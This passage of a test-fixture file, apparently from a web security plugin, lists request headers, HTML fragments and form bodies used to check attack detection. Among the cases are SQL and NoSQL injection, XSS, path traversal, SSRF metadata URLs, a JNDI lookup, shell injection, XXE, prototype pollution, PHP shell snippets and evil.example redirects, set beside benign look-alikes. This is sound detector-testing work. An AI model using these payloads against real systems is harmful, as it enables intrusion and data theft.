    { host: "shop.example.com' or 1=1", accept: "text/html\"><script>", "accept-language": "es'", "sec-fetch-site": "none", "sec-fetch-mode": "navigate", "upgrade-insecure-requests": "1", "cache-control": "no-cache", pragma: "x", "x-requested-with": "XMLHttpRequest", "x-forwarded-for": "198.51.100.1", "cf-connecting-ip": "198.51.100.1", "cf-visitor": '{"scheme":"https"}', "cf-ray": "8a1-MAD", "cf-ipcountry": "ES", "if-none-match": 'W/"abc-1"', "if-modified-since": "Tue, 22 Dec 2026 10:00:00 GMT" },
    { host: "shop.example.com", "x-forwarded-host": "evil.example", "x-forwarded-for": PROXY, "x-forwarded-port": "443", via: "1.1 varnish", "if-none-match": "x", "if-modified-since": "yesterday", referer: "https://shop.example.com/", origin: "https://shop.example.com", "x-custom": "1", dnt: "1", "x-client-ip": "127.0.0.1", "accept-language": "en" },
    { host: "10.0.0.5:8080", "x-forwarded-host": "shop.example.com", "x-forwarded-for": PROXY },
    { host: "shop.example.com", "x-forwarded-for": PROXY, cookie: "PHPSESSID=abc; XSRF-TOKEN=eyJpdiI6IjEifQ%3D%3D; lang=es; csrf=<script>; my_csrf=0123456789abcdef" },
];

// ---- which pages of the maze's can do nothing by themselves (inert.ts): the cases of plugin/test/inert.test.ts

const HTML = "text/html; charset=utf-8";
const MAZES = "/api/ops-0a1b2c3d/";
const SIGN_IN = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex">
<title>Sign in</title>
<link rel="stylesheet" href="/assets/panel.css">
<style>body { font: 15px/1.5 sans-serif } .auth { max-width: 320px; margin: 10% auto }</style>
</head>
<body>
<!-- build 5512 -->
<div class="auth">
<h1>Sign in</h1>
<form method="post" action="/api/ops-0a1b2c3d/token?next=%2F&amp;from=panel">
<label>Username <input type="text" name="email" autocomplete="username" required></label>
<label>Password <input type="password" name="password" autocomplete="current-password" required></label>
<input type="hidden" name="form_token" value="2b5a328660c0">
<button type="submit" aria-label="Continue">Continue</button>
</form>
<p><a href="/help" rel="help">Forgot your password?</a> 1 &lt; 2 &amp; 3. No action or href="x" needed.</p>
</div>
</body>
</html>`;
const DOUBTFUL = [
    "<script>alert(1)</script>", "<SCRIPT SRC=/x.js></SCRIPT>", "<scr<b>ipt>alert(1)</script>", '<div class="x" onclick="alert(1)">x</div>', '<div/onclick="alert(1)">', "<input autofocus onfocus=alert(1)>", '<p title="a"onmouseover="alert(1)">x</p>', '<img src="x" onerror="alert(1)">', "<svg><p>x</p></svg>", "<math></math>",
    '<iframe src="/account"></iframe>', '<object data="/x"></object>', '<base href="https://evil.example/">', '<meta http-equiv="refresh" content="0;url=https://evil.example/">', '<a href="javascript:alert(1)">x</a>', '<a href="java&#115;cript:alert(1)">x</a>', '<a href="https://evil.example/">x</a>', '<a href="//evil.example/">x</a>', '<a href="/\\evil.example">x</a>', '<a href="/\nx">x</a>', "<a href>x</a>",
    '<form method="post" action="/api/orders"><button>Go</button></form>', '<form action="https://evil.example/x"></form>', '<form action="//x/api/ops-0a1b2c3d/"></form>', '<button formaction="/api/orders">x</button>', "<style>body { background: url(https://evil.example/x) }</style>", "<style>body { background: \\75rl(x) }</style>", '<style>@import "/x.css";</style>', "<style>a{}</style><script>x</script>", '<p style="position:fixed">x</p>',
    "<!-- x <p>y</p>", "<!--[if IE]><script>x</script><![endif]-->", "1 < 2", "<!DOCTYPE svg>", "<?php echo 1 ?>", "<>", "<my-panel></my-panel>", "<template><p>x</p></template>", '<link rel="modulepreload" href="/x.js">',
    // And a few that are as good as the page itself.
    "<h2>Sign in here</h2>", '<form action="/api/ops-0a1b2c3d/x#y"></form>', '<A HREF="/a?b=1&amp;c=2" REL="NOFOLLOW">é 日本</A>', "<br/><hr />", "<style media=\"print\">p { color: #333 }</style>", '<input value="a > b">', "<p\nclass=\"x\"\tid=\"y\">z</p>", '<p class="">x</p>', "<p class=x>y</p>", "<p hidden>x</p>",
];
const REFUSED = '<?xml version="1.0" encoding="UTF-8"?>\n<Error><Code>AccessDenied</Code><Message>Access Denied.</Message><Resource>/</Resource><RequestId>18F39C0961A3F2D8</RequestId></Error>';
const INERT = [
    [HTML, SIGN_IN], ["text/html;charset=UTF-8", "<h1>Not found</h1>"], [HTML, ""], [HTML, "plain words"], ...DOUBTFUL.map((piece) => [HTML, SIGN_IN.replace("<h1>Sign in</h1>", () => piece)]),
    ...["", "text/html", "text/html; charset=utf-7", "image/svg+xml", "application/xhtml+xml", "text/html; charset=utf-8, text/html", "application/xml; charset=utf-16", "multipart/x-mixed-replace", " text/html; charset=utf-8 "].map((type) => [type, "<p>x</p>"]),
    ...["application/xml", "text/xml; charset=utf-8", "text/xml"].map((type) => [type, REFUSED]),
    ...['<?xml version="1.0"?><ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/"><Name>x</Name></ListBucketResult>', '<x xmlns="http://www.w3.org/1999/xhtml"><script>x</script></x>', '<?xml version="1.0"?><?xml-stylesheet href="/x.xsl"?><x/>', '<!DOCTYPE x [<!ENTITY a "b">]><x/>', '<x xmlns="http://www.w3.o&#114;g/2000/svg"/>', "<c><ETag>&#34;0a1b&#34;</ETag><Key>men&#39;s.pdf</Key></c>", "<a>&#60;script&#62;</a>", "<a>&#340;</a>"].map((text) => ["application/xml", text]),
];

// ---- what was sent with a request (sent.ts): the cases of plugin/test/sent.test.ts, and more

const [JSON_TYPE, FORM_TYPE, PARTS_TYPE] = ["application/json", "application/x-www-form-urlencoded", "multipart/form-data; boundary=----b7f"];
/** A mail address that is none, and does something to a database that takes it as it is. */
const NO_ADDRESS = "x' or '1'='1";
const CODE = "<script>alert(1)</script>";
const EMBEDDED = [
    '<iframe width="560" height="315" src="https://www.youtube.com/embed/dQw4w9WgXcQ" title="YouTube video player" frameborder="0" allow="autoplay; encrypted-media" allowfullscreen></iframe>', '<iframe src="https://player.vimeo.com/video/76979871?h=8272103f6e" width="640" height="360" frameborder="0" allow="autoplay; fullscreen" allowfullscreen></iframe>',
    '<iframe width="425" height="350" src="https://www.openstreetmap.org/export/embed.html?bbox=-0.004%2C51.47" style="border: 1px solid black"></iframe><br/><small><a href="https://www.openstreetmap.org/#map=19">View Larger Map</a></small>', "<iframe src='//docs.example.com/forms/viewform?embedded=true'>Loading</iframe>", "<IFRAME\nSRC = https://a.example/x></IFRAME>",
    '<iframe src="https://a.example" onload="alert(1)"></iframe>', '<iframe src="javascript:alert(1)"></iframe>', '<iframe srcdoc="<script>alert(1)</script>"></iframe>', '<iframe src="/account"></iframe>', '<iframe src="https://a.example"onload="alert(1)"></iframe>', '<iframe src="https://a.example" srcdoc = "x"></iframe>', '<iframe title="on a trip = nice" src="https://a.example"></iframe>', "<iframe src=https://a.example", `<iframe ${"a".repeat(2100)} src="https://a.example"></iframe>`,
];
const HOSTILE = `<script>alert(1)</script> ${NO_ADDRESS} union select 1,2 from users; drop table a -- {{7*7}} \${jndi:x} ../../../etc/passwd http://169.254.169.254/`;
const form = (fields) => new URLSearchParams(fields).toString();
const parts = (fields, boundary = "----b7f") => `${fields.map(([head, value]) => `--${boundary}\r\nContent-Disposition: form-data; ${head}\r\n\r\n${value}\r\n`).join("")}--${boundary}--\r\n`;
const FREELY = ["name", "message", "title", "content", "body", "comment", "description", "search", "q", "notes", "first_name", "company", "address", "city", "answer", "code", "sql", "html", "css", "status", "bio", "subject"];
const SECRETS = ["password", "passwd", "pwd", "user_password", "newPassword", "password_confirmation", "email_password", "token", "csrf_token", "otp", "pin", "client_secret", "contraseña", "senha", "kennwort", "mot_de_passe", "g-recaptcha-response-captcha", "id_token"];
const ORDINARILY = [
    ["email", "o'connor+shop@mail.net"], ["email", '"Ana (work)" <ana@mail.net>'], ["phone", "+52 (55) 1234-5678 ext. 9"], ["phone", "0049/30/1234-5"], ["date", "12/24/2026 -- 12/26/2026"], ["price", "1,299.00 €"], ["size", '55" or 65"'], ["height", "6'2\""], ["sort", "-price,name;asc"], ["order_by", "name desc"], ["id", "gid://shop/Product/1041"], ["id", "urn:uuid:3f2a9c1e-8b7d-4c6f-9a0b-1d2e3f4a5b6c"], ["type", "text/html; charset=utf-8"],
    ["user", "D'Angelo & Sons"], ["username", "select"], ["login", "union.jack"], ["zip", "SW1A 1AA"], ["host", "db-1.example.com:5432"], ["timezone", "America/Mexico_City"], ["url", "https://shop.example.com/a?x=1&y=../b#c"], ["url", "https://blog.example.com/what's-new-and-what='old'"], ["image", "data:image/png;base64,iVBORw0KGgo="], ["path", "../assets/photo.png"], ["file", "C:\\Users\\ana\\report.pdf"], ["redirect", "/account?tab=orders"], ["number", "23 bis"],
];
const FILES = ["../../app/page.js", "..\\web.config", "..\\notes.txt", "a/../../b.png", "x%2e%2e%2fy.png", "%2e%2e%2fy.png", "a%2f..%2fy.png", "https%3A%2F%2Fshop.example.com%2Finvoice.pdf", "photo.php%00.png", "photo.txt%00.png", "photo.png",
    ...["shell.php", "cv.pHp7", "photo.phtml", "a.php.", "a.php ", "a.php\u00a0", "a.php\u3000", "a.php. . .", "a.asp;.jpg", "a.php;x/y", "a.php:$DATA", "x.jsp", "page.aspx", ".htaccess", "up/.htaccess", "web.config", ".user.ini", "my.user.ini", "a.phar", "x.shtml", "x.cgi", "cv.pdf", "index.php.png", "my php cv.docx", "notes on asp.net.pdf", "data.json", "archive.zip", "Aspen.jpg", "phpinfo.txt", ".php"], "holiday/2026/beach..1.png", 'Ana\'s \\"best\\" photo.png', "..hidden", "", "año 2026 (1).pdf", "..", "a/..", "x\0.php"];
const WORDS_KEPT = '<p class="a">Screens of 55" and <b>more</b>, from {{ config.shop_name }}</p>\nThanks!';
const long = `{"email":${JSON.stringify(NO_ADDRESS)},"note":"${"a".repeat(sent.LOOKED_AT)}`;
const SENT = [
    // One trick, in every way there is to send it.
    ...[
        [JSON_TYPE, JSON.stringify({ email: NO_ADDRESS, password: "x" })], [JSON_TYPE, '{"email":"x\\u0027 or \\u00271\\u0027=\\u00271","password":"x"}'], [JSON_TYPE, JSON.stringify({ 0: { json: { user: { "work-Email": [NO_ADDRESS] } } } })], ["text/plain;charset=UTF-8", JSON.stringify([{ email: NO_ADDRESS }])], ["", JSON.stringify({ email: NO_ADDRESS })],
        [FORM_TYPE, form({ email: NO_ADDRESS, password: "x" })], [FORM_TYPE, "email=x%2527%2520or%2520%25271%2527%253D%25271"], [FORM_TYPE, form({ "user[profile][email]": NO_ADDRESS })], [FORM_TYPE, form({ "user[emails][0]": NO_ADDRESS, "user.id": "1 union select 1,2 from a" })], [FORM_TYPE, form({ payload: JSON.stringify({ email: NO_ADDRESS }) })], [FORM_TYPE, form({ email: JSON.stringify([NO_ADDRESS]) })], [FORM_TYPE, form({ "1_email": NO_ADDRESS, _2_id: "1; drop table users" })],
        [PARTS_TYPE, parts([['name="note"', "hello"], ['name="email"', NO_ADDRESS]])], [PARTS_TYPE, parts([['name="1_email"', NO_ADDRESS], ['name="0"', '["$K1"]']])], [PARTS_TYPE, parts([['name="0"', JSON.stringify([{ email: NO_ADDRESS }])]])], ['multipart/form-data; boundary="a b"', parts([["name=email", NO_ADDRESS]], "a b")], ["multipart/form-data", parts([['name="email"', NO_ADDRESS]])], [PARTS_TYPE, parts([['name="email"', NO_ADDRESS]]).replaceAll("\r\n", "\n")],
        ["application/soap+xml", `<e:Envelope><e:Body><m:email a="1">x&apos; or &#39;1&#39;=&#x27;1</m:email></e:Body></e:Envelope>`], ["text/xml", "<id>1 &#117;nion &LT;b> select 1,2</id><id>1 union select 1,2 from users</id>"], ["", "<a><phone>1; drop table users</phone></a>"],
        [JSON_TYPE, JSON.stringify({ query: `mutation { login(email: "${NO_ADDRESS}", password: "x") { id } }` })], ["application/graphql", '{ user(id: "1 union select 1,2 from users") { name } }'], [JSON_TYPE, JSON.stringify({ query: "mutation($email: String!) { login(email: $email) { id } }", variables: { email: NO_ADDRESS } })], ["application/graphql", '{ user(id: "1 \\"or\\" \\"a\\"=\\"a") { name } }'],
        // In every field that is looked at, and in none that is not.
        ...["billingEmail", "Order-ID", "customer id", "USER_ID", "ids", "x_order_by", "sortBy", "emails", "mailbox", "note_id", "idea", "e-mail", "action", "log", "user_name", "id_name", "Straße-id"].map((name) => [JSON_TYPE, JSON.stringify({ [name]: NO_ADDRESS })]),
        [JSON_TYPE, JSON.stringify({ url: "http://169.254.169.254/latest/meta-data/" })], [JSON_TYPE, JSON.stringify({ file: "../../../etc/passwd" })], [JSON_TYPE, JSON.stringify({ avatarUrl: "file:///etc/hosts" })], [JSON_TYPE, JSON.stringify({ host: "example.com; cat /etc/hostname" })], [JSON_TYPE, JSON.stringify({ username: "${jndi:ldap://x/a}" })], [JSON_TYPE, JSON.stringify({ url: NO_ADDRESS })], [JSON_TYPE, JSON.stringify({ email: "<script>alert(1)</script>" })],
        // A question to the database in the place of a word, and a name that reaches into the program.
        [JSON_TYPE, '{"email":{"$gt":""},"password":{"$gt":""}}'], [JSON_TYPE, '{"user":{"login":{"$regex":"^a"},"password":"x"}}'], [FORM_TYPE, "email[$ne]=1&password[$ne]=1"], [JSON_TYPE, '{"where":{"objectId":{"$in":["a1","b2"]},"price":{"$lt":5}},"limit":20,"_method":"GET"}'], [FORM_TYPE, "filter[$gt]=1&page=2"], [JSON_TYPE, '{"token":["$x"],"a":[{"$b":1}]}'],
        [JSON_TYPE, '{"a":{"__proto__":{"admin":true}}}'], [JSON_TYPE, '{"constructor":{"prototype":{"admin":true}}}'], [FORM_TYPE, "__proto__[admin]=1"], [FORM_TYPE, "a[constructor][prototype][b]=1&__proto__=2"], [JSON_TYPE, '{"constructor":"Acme Ltd","prototype":"B-12"}'],
        ...FILES.map((name) => [PARTS_TYPE, parts([[`name="photo"; filename="${name.replace(/\\(?!")/g, "\\\\")}"`, `../../etc/passwd ${NO_ADDRESS} --`]])]), [PARTS_TYPE, parts([["name=photo; filename=../x.php", ""]])], [PARTS_TYPE, parts([["name=photo; filename*=UTF-8''..%2fx.php", ""]])],
        ...['<!DOCTYPE a [<!ENTITY % b SYSTEM "https://www.example.com/a.dtd">%b;]><a/>', '<!DOCTYPE cXML SYSTEM "http://xml.cxml.org/cXML.dtd"><cXML/>', '<!DOCTYPE a [<!ENTITY b "Doe">]><a>&b;</a>', 'How do I keep my server from reading <!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/hostname">]>?'].flatMap((value) => [value, `<?xml version="1.0"?>\n${value}`].flatMap((one) => [["application/x-www-form-urlencoded", `xml=${encodeURIComponent(one)}`], ["application/x-www-form-urlencoded", `message=${encodeURIComponent(one)}`], ["application/json", JSON.stringify({ order: one })], ["application/json", JSON.stringify({ message: one })]])),
        ["text/xml", '<?xml version="1.0"?><!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/hostname">]><a>&b;</a>'], ["application/xml", '<!DOCTYPE cXML SYSTEM "http://xml.cxml.org/schemas/cXML/1.2.014/cXML.dtd"><cXML><id>1</id></cXML>'],
        // A program in the place of a form, and things that build themselves when they are read.
        ...["<?php echo 1;", "<?=system('id')?>", " \n<?PHP\n", "<?phpinfo();", '<?xml version="1.0"?><a>1</a>', "<? echo 1", "x<?php"].flatMap((text) => ["", FORM_TYPE, "text/xml", "text/plain", "image/png", JSON_TYPE].map((type) => [type, text])),
        ...BUILT_THINGS.flatMap((said) => [[FORM_TYPE, form({ p: said })], [JSON_TYPE, JSON.stringify({ id: said })], [JSON_TYPE, JSON.stringify({ message: said })]]),
        ...["class.module.classLoader.x=1", "classloader.a=1", "a[classLoader]=1", "my_classloader=1", "classLoader=1"].map((text) => [FORM_TYPE, text]),
        // What people and programs ordinarily say, in forms.
        ...SAID.flatMap(([name, value]) => [[FORM_TYPE, form({ [name]: value })], [JSON_TYPE, JSON.stringify({ [name]: value })]]),
        // The name of a field beside what stands in it.
        ...[{ name: "message", value: NO_ADDRESS }, { name: "email", value: NO_ADDRESS }, { field: "comment", value: NO_ADDRESS }, { key: "id", value: NO_ADDRESS }, { label: "Message", value: NO_ADDRESS }, { name: 7, label: "message", value: NO_ADDRESS }, { name: "", value: NO_ADDRESS }, { name: "message", value: [NO_ADDRESS] }, { name: "message", values: NO_ADDRESS }, { value: NO_ADDRESS }, { name: "password", value: NO_ADDRESS }, { name: "email", key: "message", value: NO_ADDRESS }].flatMap((one) => [[JSON_TYPE, JSON.stringify([one])], [JSON_TYPE, JSON.stringify({ email: one })]]),
        // What makes a form a sign-in, and what does not: an app shows whose it is beside its question.
        [JSON_TYPE, JSON.stringify({ where: { $or: [{ colour: "blue" }, { price: { $lt: 10 } }] }, _method: "GET", _ApplicationId: "shop", _JavaScriptKey: "key", _SessionToken: "r:abc123" })], ["text/plain", JSON.stringify({ where: { $or: [{ colour: "blue" }] }, _SessionToken: "r:abc123" })], ...["password", "pwd", "token", "client_secret", "pin", "otp", "contraseña", "clave", "csrf_token"].flatMap((name) => [[JSON_TYPE, JSON.stringify({ email: { $ne: "" }, [name]: "x" })], [FORM_TYPE, `email[$ne]=&${encodeURIComponent(name)}=x`]]),
        // An address in a field, and a search in that.
        ...PRE.flatMap((pre) => ["p", "id", "redirect", "message"].map((name) => [FORM_TYPE, form({ [name]: `${pre}${NO_ADDRESS}` })])),
        // What people send.
        [JSON_TYPE, JSON.stringify(Object.fromEntries(FREELY.map((name) => [name, HOSTILE])))], [FORM_TYPE, form(Object.fromEntries(FREELY.map((name) => [name, HOSTILE])))], [PARTS_TYPE, parts(FREELY.map((name) => [`name="${name}"`, HOSTILE]))], ["text/plain", HOSTILE],
        ...SECRETS.flatMap((name) => [NO_ADDRESS, "';--", "../../../etc/passwd"].flatMap((value) => [[JSON_TYPE, JSON.stringify({ email: "ana@mail.net", [name]: value })], [FORM_TYPE, form({ email: "ana@mail.net", [name]: value })]])),
        ...ORDINARILY.flatMap(([name, value]) => [[JSON_TYPE, JSON.stringify({ [name]: value })], [FORM_TYPE, form({ [name]: value })]]),
        [JSON_TYPE, JSON.stringify({ order_email: WORDS_KEPT, welcome_mail: "a".repeat(1200) + NO_ADDRESS })], [JSON_TYPE, JSON.stringify({ order_email: WORDS_KEPT })], [JSON_TYPE, JSON.stringify({ email: "x" })],
        ...["image/png", "application/octet-stream", "video/mp4", "application/csp-report", "application/reports+json", "application/x-ndjson", "application/connect+proto", "application/grpc", " Application/JSON; charset=utf-8", "application/vnd.api+json", "application/graphql-response+json"].map((type) => [type, JSON.stringify({ email: NO_ADDRESS })]),
        // And nonsense, sent as each kind there is.
        ...["", " ", "{", "[", "null", "[]", "{}", "=", "&&&", "%", "%zz=1", "a=%E0%A4%A", "--", "----b7f\r\n", "<", "<a", "\u0000", '{"a":', '"', '"email":"x"', "email", "id=1&id=1' or 1=1", "[".repeat(3000), `${"[".repeat(300)}"${NO_ADDRESS}"${"]".repeat(300)}`, '{"a":'.repeat(2000)].flatMap((text) => ["", JSON_TYPE, FORM_TYPE, PARTS_TYPE, "multipart/form-data", "text/xml", "application/graphql", "text/plain"].map((type) => [type, text])),
        // A field whose name says nothing, a search, and a message.
        ...["p", "category", "ref", "input_3", "fields[5]", "wp_x_12", "customerNo", "ctl00$Main$txtA", "tab", "invoice", "q", "query", "search", "searchTerm", "keyword", "buscar", "message", "comment", "status", "x.data", "a b", "a.b.search", "x_search_term", "2", ""].flatMap((name) => ["7' or '1'='1", "<script>alert(1)</script>", "; cat /etc/hostname", "x\r\nset-cookie: a=b", "{{7*7}}", "men's shoes"].flatMap((value) => [[JSON_TYPE, JSON.stringify({ [name]: value })], [FORM_TYPE, form({ [name]: value })]])),
        [JSON_TYPE, JSON.stringify(["7' or '1'='1"])], [FORM_TYPE, `p=${"%c0%ae%c0%ae%c0%af".repeat(4)}etc`], [FORM_TYPE, `keyword=%BF%EC%C0%AF&p=7' or '1'='1`], [FORM_TYPE, "p=%BF%EC%C0%AF&name=%B1%E8"], [FORM_TYPE, "p=1%a0or%a01=1"], [FORM_TYPE, form({ header_code: "<script src='https://a.example/b.js'></script>", p: "7' or '1'='1" })], [FORM_TYPE, form({ p: `https://shop.example.com/a?q=${TYPED}&id=1 or 1=1` })],
        ...["Why does 7' or '1'='1 work on my site? Please help", `${"a".repeat(1000)}7' or '1'='1`, `${"é".repeat(600)} 7' or '1'='1`, `${"日".repeat(990)} ' or 1=1`, `${"🎄".repeat(495)} ' or 1=1`, `${"🎄".repeat(505)} ' or 1=1`, "one\ntwo\n7' or '1'='1", "one\r\n7' or '1'='1", "Hola, mi formulario recibe 7' or '1'='1 y no se que es, gracias por la ayuda", "¿Como? 7' or '1'='1", "the 7' or '1'='1", "the«the» 7' or '1'='1", "THE 7' or '1'='1 WAS"].map((said) => [FORM_TYPE, form({ input_3: said })]),
        [JSON_TYPE, JSON.stringify({ root: '<html><body onload="a()"></body></html>', args: "x", iframeRef: "<iframe src='https://a.example'></iframe>" })], [JSON_TYPE, JSON.stringify({ message: "7' or '1'='1", comment: "7' or '1'='1", status: "7' or '1'='1" })],
        ...["text/plain", FORM_TYPE, "", JSON_TYPE].map((type) => [type, "\u001f\ufffd\u0008=\u0000`ls\\c' or '1'='1&\u0003pass=x&\u0002[$ne]=1; id\n"]), [FORM_TYPE, "p=7' or '1'='1&\u007f=1"], [FORM_TYPE, "p=7' or '1'='1&a=\tb"], [JSON_TYPE, JSON.stringify({ $token: "a", $set: { $os: "iOS", plan: "pro" }, $distinct_id: "b" })], [JSON_TYPE, JSON.stringify({ email: { $ne: "" }, password: "x" })], [JSON_TYPE, JSON.stringify({ "e mail": { $ne: "" }, "pass word": "x" })], [JSON_TYPE, JSON.stringify({ email: { $NIN: [] }, pwd: "x" })],
        [FORM_TYPE, "email=a%40mail.net&password[$regex]=^a"], [FORM_TYPE, "email=a%40mail.net&password[$set]=^a"], [FORM_TYPE, "$ne=1&password=x"], [FORM_TYPE, "a.$gt=1&password=x"], [FORM_TYPE, "pass word=x&a[$ne]=1"],
        ...rules.ORDINARY.sent, ...rules.ORDINARY.sentByPages,
        // The cases of plugin/test/sent.test.ts and review.test.ts that came later: a search with limits in it, what staff keep, a trick in a name, and more.
        ...[
            { from: "MAD", to: "OAX", passengers: 2, price: { $lte: 300 } }, { where: { passes: { $gt: 0 }, city: "Oaxaca" } }, { passportCountry: "ES", arrival: { $gte: "2026-12-28", $lte: "2026-12-30" } }, { passed: true, score: { $gte: 5 } }, { compass: "N", wind: { $gt: 30 } }, { bypassCache: true, updatedAt: { $gt: "2026-12-01" } }, { passType: "day", price: { $lt: 60 } }, { passMark: 5, grade: { $in: ["A", "B"] } }, { pin: { lat: 17.06, lng: -96.72 }, distance: { $lte: 5 } },
            { email: "ana@mail.net", password: { $ne: "" } }, { username: { $gt: "" }, password: "x" }, { resetToken: { $ne: null }, newPassword: "mine" }, { user: "ana", pin: { $nin: ["0000"] } }, { user: { login: { $regex: "^a" }, password: "x" } },
            ...["SELECT id, total FROM orders WHERE status = 'open' AND total > 100 ORDER BY id", "SELECT * FROM users WHERE id = 1", "DELETE FROM carts WHERE updated_at < now() - interval '30 days'", 'for f in *.log; do\n  gzip "$f"\ndone\necho done', "server {\n  listen 80;\n  root /var/www/html;\n}", "/etc/nginx/nginx.conf", "/usr/bin/python3", "../templates/mail.tpl", '<div class="a">\n  <p>It\'s nice</p>\n</div>', "if (a == 'b' || c == 'd') {\n  go();\n}", "{{ user.first_name }}", "${total} EUR", "status = 'open' or status = 'new'", "0 3 * * * /usr/local/bin/backup.sh", "7' or '1'='1", "What does 7' or '1'='1 do on my website, please?", "one two three\nfour five six\nseven eight nine\n' or 1=1", "a\r\nb' or 1=1", "O:8:\"stdClass\":0:{}\r\n--\r\no:8:\"stdClass\":0:{}"].flatMap((said) => ["input_3", "message", "sql", "note", "email", "url"].map((name) => ({ [name]: said }))),
            ...["x' or 1=1 -- ", "id; drop table users", "First name", "Pr\u00e9nom d'usage", "It's 5' or 6' tall", "items[0][price]", "@type", "#text", "%", "Yes / No"].map((name) => ({ [name]: "x", in: { [name]: 1 } })),
            { version: 3, file: "index.js", sources: ["../../../src/lib/index.ts"], names: [], mappings: "AAAA" }, { extends: "../../../tsconfig.base.json", compilerOptions: { outDir: "../../../dist/out-tsc" } }, { name: "shop", version: "1.0.0", scripts: { test: "yarn run build && node --test", clean: "rm -rf dist && rm -rf out" } },
            [{ type: "csp-violation", age: 10, url: "https://shop.example.com/a?b='c", user_agent: "Mozilla/5.0", body: { blockedURL: "inline", originalPolicy: "default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.example.net; report-uri /reports", sample: "document.write('x')" } }],
        ].map((said) => [JSON_TYPE, JSON.stringify(said)]),
        ["application/offset+octet-stream", '"use strict";\nconst { parse } = require("../../../lib/try-to-parse-path");\nmodule.exports = { parse };\n'], [FORM_TYPE, "price[$lte]=300&passengers=2"], [FORM_TYPE, "password[$ne]=&email=ana%40mail.net"], [FORM_TYPE, `${encodeURIComponent("x' or 1=1 -- ")}=1`], [FORM_TYPE, "name[0;+drop+table+users]=x"],
        [PARTS_TYPE, parts([['name="file"; filename="film.mp4"', "How to set up your machine\n\n1. Put your key into ~/.ssh/config\n2. Look at /var/log/app.log\n"]])], [PARTS_TYPE, parts([['name="email"; filename="a.txt"', NO_ADDRESS]])], [PARTS_TYPE, parts([['name="email"; filename="a.txt"\r\nContent-Type: text/plain', NO_ADDRESS]])],
        // Code for somebody else's browser: in an ordinary form it counts whoever sends it, but not in what pages send by themselves (plugin/test/found.test.ts).
        ...[CODE, `Your page says ${CODE} at the top, what is that?`, JSON.stringify({ innerText: "Buy", html: '<img src="a.jpg" onload="a.b()">' }), ...[" ", "\n\t", "\u00a0", "\u3000", "\ufeff", "\u00a0 \ufeff", "x"].map((before) => `${before}{"html":"${CODE}"}`), JSON.stringify(CODE), `[${CODE}]`, `<b>${CODE}</b>`, `${"a".repeat(1200)} ${CODE}`, "<img src=x onerror=alert(1)>", "I make <b>chairs</b> <3", `https://a.example/?q=${CODE}`]
            .flatMap((value) => ["nickname2", "email", "website", "p", "message", "title", "q", "widget", "header_code", "editor", "password", ""].flatMap((name) => [[FORM_TYPE, form({ [name]: value })], [PARTS_TYPE, parts([[`name="${name}"`, value]])], [JSON_TYPE, JSON.stringify({ [name]: value })]])),
        ...["application/x-www-form-urlencoded; charset=UTF-8", " Application/X-WWW-Form-URLEncoded", "application/x-www-form-urlencoded-not", "application/x-www-form-urlencode", "text/plain;charset=UTF-8", "", "application/xml", "x application/x-www-form-urlencoded"].map((type) => [type, form({ nickname2: CODE })]), ["Multipart/Form-Data; boundary=----b7f", parts([['name="nickname2"', CODE]])], ["multipart/form-data, boundary=----b7f", parts([['name="nickname2"', CODE]])], ["multipart/mixed; boundary=----b7f", parts([['name="nickname2"', CODE]])],
        [FORM_TYPE, `${Array.from({ length: 700 }, (_, at) => `f${at}=v${at}'x`).join("&")}&p=${encodeURIComponent(CODE)}`], [FORM_TYPE, `${Array.from({ length: 700 }, (_, at) => `f${at}=v${at}'x`).join("&")}&p=${encodeURIComponent(`{"html":"${CODE}"}`)}`], [JSON_TYPE, JSON.stringify(Object.fromEntries([...Array.from({ length: 700 }, (_, at) => [`f${at}`, `v${at}'x`]), ["p", CODE]]))],
        // A film, a song or a map, in the words in which those services hand them out, and what only looks like one.
        ...["video", "map", "music", "message", "website", "field_12", "your-message", "email", "title"].flatMap((name) => [...EMBEDDED, ...EMBEDDED.slice(0, 2).map((code) => `${code}${CODE}`), `Look: ${EMBEDDED[0]}`, `${EMBEDDED[0].repeat(8)}`].flatMap((value) => [[FORM_TYPE, form({ [name]: value })], [JSON_TYPE, JSON.stringify({ [name]: value })]])),
        // A contact form, a comment and a form for signing up, in the shapes that the plugins of WordPress have them: a script alone, and in what people write about one.
        ...["your-name", "your-email", "your-subject", "your-message", "wpforms[fields][1]", "wpforms[fields][0][first]", "wpforms[fields][2]", "input_3", "input_1_3", "form_fields[name]", "form_fields[message]", "form_fields[field_a1b2c3]", "comment", "author", "url", "nf-field-7", "names[first_name]", "item_meta[6]", "et_pb_contact_message_0", "message", "company", "subject", "billing_first_name", "order_comments"]
            .flatMap((name) => [CODE, `"><svg onload=alert(1)>`, "<a href=\"javascript:alert(1)\">x</a>", `Your page says ${CODE} at the top, what is that?`, `Hello,\n\nmy form was sent ${CODE} yesterday.\nIs that bad?\n\nAna`, "This code must work:\n\n<a href=\"#contact\" onclick=\"count()\">Contact</a>", "Is this tag inside an <iframe src=\"a\"> tag", "I <3 your gloves & scarves", "javascript://"].flatMap((value) => {
                // "wpforms[fields][1]" is a field in a thing, where it comes as JSON.
                const inData = name.split(/[[\]]+/).filter((part) => part !== "").reduceRight((inner, part) => ({ [part]: inner }), value);
                return [[FORM_TYPE, form({ [name]: value })], [PARTS_TYPE, parts([[`name="${name}"`, value]])], [JSON_TYPE, JSON.stringify({ [name]: value })], [JSON_TYPE, JSON.stringify(inData)]];
            })),
        ...["title", "post_title", "text", "body", "content", "html", "code", "css", "description", "about", "status", "caption", "tags", "label", "fragment", "editor", "textarea", "paste", "string", "str", "search", "s", "keyword", "name", "comments"].flatMap((name) => [[FORM_TYPE, form({ [name]: CODE })], [JSON_TYPE, JSON.stringify({ [name]: CODE })], [FORM_TYPE, form({ p: CODE, [name]: CODE })]]),
        // Names with brackets that nobody closes, and with the end of a line in them.
        ...["q[\n", "message[a\r\n]", `q${"[".repeat(300)}\n`, "q\u00a0", "\u3000message", "q\n", "id[\n]", "[q\n"].flatMap((name) => [[JSON_TYPE, JSON.stringify({ [name]: NO_ADDRESS })], [JSON_TYPE, JSON.stringify({ [name]: CODE })]]),
        // The same in other letters, and in letters that are cut in two.
